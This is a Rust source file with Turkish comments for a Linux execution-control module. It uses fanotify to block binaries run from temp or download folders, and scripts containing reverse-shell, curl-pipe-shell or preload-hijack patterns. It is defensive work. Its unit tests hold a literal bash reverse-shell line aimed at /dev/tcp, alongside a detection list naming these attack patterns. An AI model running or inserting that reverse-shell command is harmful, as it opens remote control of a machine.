//! Çalıştırma denetimi (yalnız `calistirma_politikasi = engelle`):
//! fanotify `FAN_OPEN_EXEC_PERM` ile her `execve` çekirdekte BEKLETİLİR,
//! Kargu izin/ret yanıtı verir.
//!
//! Karar kuralları ([`karar`]):
//! * Sistem yolları (/usr, /bin, /sbin, /lib*, /opt, /snap) → hemen izin
//!   (yalnız root yazabilir; dosya okunmaz, gecikme ~mikrosaniye).
//! * Geçici dizinler ve İndirilenler → izin listesinde (sha256) değilse RET.
//! * Diğer yerler (ev dizini, ~/.local/bin, derleme çıktıları) → içerik
//!   taranır; kritik kalıp (ters kabuk, curl|sh, gizlenmiş yük çalıştırma,
//!   ld.so.preload) varsa RET.
//!
//! Hata toleransı: karar fonksiyonu panik ederse ya da dosya okunamazsa
//! İZİN verilir (fail-open) — sistemin kilitlenmesi daha büyük risk.
//! Kargu ölürse fanotify fd'si kapanır, çekirdek bekleyenlerin hepsine izin
//! verir. YZ bu yolda hiç beklenmez (gecikme bütçesi).

use crate::dosya::RiskOnbellegi;
use crate::izin::Izinler;
use crate::olay::{Olay, Tur};
use crate::proc::{self, Surec};
use crate::tara;
use serde_json::json;
use std::sync::mpsc::Sender;
use std::sync::{Arc, RwLock};

const FAN_CLOEXEC: u32 = 0x0000_0001;
const FAN_CLASS_CONTENT: u32 = 0x0000_0004;
const FAN_UNLIMITED_QUEUE: u32 = 0x0000_0010;
const FAN_MARK_ADD: u32 = 0x0000_0001;
const FAN_MARK_MOUNT: u32 = 0x0000_0010;
const FAN_OPEN_EXEC_PERM: u64 = 0x0004_0000;
const FAN_ALLOW: u32 = 0x01;
const FAN_DENY: u32 = 0x02;

const SISTEM_YOLLARI: &[&str] = &["/usr/", "/bin/", "/sbin/", "/lib/", "/lib64/", "/lib32/", "/opt/", "/snap/"];
const KRITIK: &[&str] = &["dev_tcp", "ters_kabuk_kalibi", "curl_pipe_sh", "base64_calistirma", "ld_so_preload", "uzanti_yaniltici"];

#[derive(Debug, PartialEq)]
pub enum Karar {
    Izin,
    Ret(Vec<&'static str>),
}

/// Saf karar fonksiyonu: `oku` dosyanın (sha256, rapor) bilgisini getirir;
/// yalnız gerekirse çağrılır.
pub fn karar(
    yol: &str,
    izin: &Izinler,
    oku: impl FnOnce() -> Option<(Option<String>, tara::DosyaRaporu)>,
) -> Karar {
    if SISTEM_YOLLARI.iter().any(|p| yol.starts_with(p)) {
        return Karar::Izin;
    }
    let riskli_yer = proc::gecici_mi(yol) || proc::indirme_dizininde_mi(yol);
    let Some((ozet, rapor)) = oku() else { return Karar::Izin };
    if ozet.as_ref().is_some_and(|h| izin.dosya.contains(h)) {
        return Karar::Izin;
    }
    // İkililerde dizge kalıpları (ör. güvenlik araçlarının içindeki "/dev/tcp/")
    // engellemek için fazla gürültülü: ELF yalnız yeri ya da yanıltıcı uzantısı
    // yüzünden reddedilir; dizge işaretleri dosya olayında uyarı olarak kalır.
    let mut neden: Vec<&'static str> = rapor
        .isaretler
        .iter()
        .copied()
        .filter(|i| KRITIK.contains(i) && (!rapor.tur.elf || *i == "uzanti_yaniltici"))
        .collect();
    if riskli_yer {
        neden.insert(0, if proc::gecici_mi(yol) { "gecici_dizin" } else { "indirme_dizini" });
    }
    if neden.is_empty() {
        Karar::Izin
    } else {
        for i in rapor.isaretler.iter().copied() {
            if !neden.contains(&i) && i != "calistirilabilir" {
                neden.push(i);
            }
        }
        Karar::Ret(neden)
    }
}

pub struct CalistirmaDenetcisi {
    gonder: Sender<Olay>,
    izinler: Arc<RwLock<Izinler>>,
    onbellek: RiskOnbellegi,
}

impl CalistirmaDenetcisi {
    pub fn yeni(gonder: Sender<Olay>, izinler: Arc<RwLock<Izinler>>, onbellek: RiskOnbellegi) -> Self {
        CalistirmaDenetcisi { gonder, izinler, onbellek }
    }

    pub fn calis(self, baglama_noktalari: &[&str]) {
        let fd = unsafe {
            libc::fanotify_init(
                FAN_CLOEXEC | FAN_CLASS_CONTENT | FAN_UNLIMITED_QUEUE,
                (libc::O_RDONLY | libc::O_LARGEFILE | libc::O_CLOEXEC) as u32,
            )
        };
        if fd < 0 {
            let e = std::io::Error::last_os_error();
            let _ = self.gonder.send(Olay::yeni(
                Tur::KalkanDurumu,
                "fanotify",
                format!("Çalıştırma denetimi başlatılamadı (engelle politikası etkisiz): {e}"),
                json!({"hata": e.to_string()}),
            ));
            return;
        }
        let mut isaretli = 0;
        for n in baglama_noktalari {
            let c = std::ffi::CString::new(*n).unwrap();
            let r = unsafe {
                libc::fanotify_mark(fd, FAN_MARK_ADD | FAN_MARK_MOUNT, FAN_OPEN_EXEC_PERM, libc::AT_FDCWD, c.as_ptr())
            };
            if r == 0 {
                isaretli += 1;
            }
        }
        if isaretli == 0 {
            let _ = self.gonder.send(Olay::yeni(Tur::KalkanDurumu, "fanotify", "Çalıştırma denetimi hiçbir bağlama noktasına kurulamadı", json!({})));
            unsafe { libc::close(fd) };
            return;
        }
        let mut tampon = vec![0u8; 4096 * 4];
        loop {
            let n = unsafe { libc::read(fd, tampon.as_mut_ptr().cast(), tampon.len()) };
            if n <= 0 {
                continue;
            }
            let n = n as usize;
            let mut o = 0usize;
            while o + 24 <= n {
                let uz = u32::from_ne_bytes(tampon[o..o + 4].try_into().unwrap()) as usize;
                let maske = u64::from_ne_bytes(tampon[o + 8..o + 16].try_into().unwrap());
                let efd = i32::from_ne_bytes(tampon[o + 16..o + 20].try_into().unwrap());
                let pid = i32::from_ne_bytes(tampon[o + 20..o + 24].try_into().unwrap());
                if uz < 24 {
                    break;
                }
                o += uz;
                if efd < 0 {
                    continue;
                }
                let izin_ver = if maske & FAN_OPEN_EXEC_PERM != 0 {
                    std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| self.degerlendir(efd, pid))).unwrap_or(true)
                } else {
                    true
                };
                let yanit_ = [efd.to_ne_bytes(), (if izin_ver { FAN_ALLOW } else { FAN_DENY }).to_ne_bytes()].concat();
                unsafe {
                    libc::write(fd, yanit_.as_ptr().cast(), yanit_.len());
                    libc::close(efd);
                }
            }
        }
    }

    fn degerlendir(&self, efd: i32, pid: i32) -> bool {
        let yol = std::fs::read_link(format!("/proc/self/fd/{efd}")).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        if yol.is_empty() {
            return true;
        }
        let izin = self.izinler.read().map(|i| i.clone()).unwrap_or_default();
        let k = karar(&yol, &izin, || {
            // Olay fd'si üzerinden oku (yeniden açmak yarış yaratır ve exec izni ister).
            use std::os::fd::FromRawFd;
            let dup = unsafe { libc::dup(efd) };
            if dup < 0 {
                return None;
            }
            let mut f = unsafe { std::fs::File::from_raw_fd(dup) };
            let r = tara::rapor(&yol, &mut f).ok()?;
            let ozet = crate::sha256::dosya_ozeti(&mut f, 64 * 1024 * 1024);
            Some((ozet, r))
        });
        match k {
            Karar::Izin => true,
            Karar::Ret(isaretler) => {
                let ozet = self.onbellek.lock().ok().and_then(|m| m.get(&yol).and_then(|x| x.0.clone()));
                let ozet = ozet.or_else(|| {
                    let mut f = std::fs::File::open(&yol).ok()?;
                    crate::sha256::dosya_ozeti(&mut f, 64 * 1024 * 1024)
                });
                let s = Surec::oku(pid);
                let o = Olay::yeni(
                    Tur::CalistirmaEngellendi,
                    yol.clone(),
                    format!("{} çalıştırılması engellendi", yol.rsplit('/').next().unwrap_or(&yol)),
                    json!({"yol": yol, "sha256": ozet, "baslatan": s.as_ref().map(Surec::json),
                           "agac": s.as_ref().map(|s| proc::agac_json(&proc::atalar(s.pid, 5)))}),
                )
                .isaretler(isaretler);
                let _ = self.gonder.send(o);
                false
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rapor(yol: &str, icerik: &[u8]) -> Option<(Option<String>, tara::DosyaRaporu)> {
        Some((Some(crate::sha256::ozet(icerik)), tara::icerik_raporu(yol, icerik, icerik.len() as u64, true)))
    }

    #[test]
    fn kararlar() {
        let i = Izinler::default();
        assert_eq!(karar("/usr/bin/ls", &i, || panic!("sistem yolu okunmamalı")), Karar::Izin);
        assert!(matches!(karar("/tmp/x", &i, || rapor("/tmp/x", b"\x7fELF")), Karar::Ret(_)));
        assert_eq!(karar("/home/a/proje/target/debug/app", &i, || rapor("/x", b"\x7fELF zararsiz")), Karar::Izin);
        // içinde kalıp dizgesi olan ikili (ör. kargu'nun kendisi) ev dizininde engellenmez
        assert_eq!(karar("/home/a/bin/arac", &i, || rapor("/home/a/bin/arac", b"\x7fELF\0\0/dev/tcp/\0bash -i\0")), Karar::Izin);
        assert!(matches!(karar("/home/a/fatura.pdf", &i, || rapor("/home/a/fatura.pdf", b"\x7fELF\0")), Karar::Ret(_)));
        assert!(matches!(
            karar("/home/a/.local/bin/x", &i, || rapor("/x", b"#!/bin/sh\nbash -i >& /dev/tcp/1.2.3.4/1 0>&1")),
            Karar::Ret(v) if v.contains(&"dev_tcp")
        ));
        let izinli = Izinler::ayristir(&format!("dosya {}", crate::sha256::ozet(b"\x7fELF")));
        assert_eq!(karar("/tmp/x", &izinli, || rapor("/tmp/x", b"\x7fELF")), Karar::Izin);
        // okunamayan dosya: fail-open
        assert_eq!(karar("/tmp/y", &i, || None), Karar::Izin);
    }
}
